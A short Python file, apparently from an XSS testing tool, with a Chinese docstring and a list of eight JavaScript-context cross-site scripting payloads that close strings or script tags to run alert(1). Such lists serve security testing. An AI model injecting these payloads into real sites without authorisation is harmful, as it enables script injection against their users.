"""
JavaScript上下文Payload（增加闭合、注释、编码）
"""
JS_PAYLOADS = [
    "\";alert(1);//",
    "';alert(1);//",
    "</script><script>alert(1)</script>",
    "\";alert(1)\";",
    "';alert(1)';",
    "\\\";alert(1);//",
    "`+alert(1)+`",
    "alert(1)",
]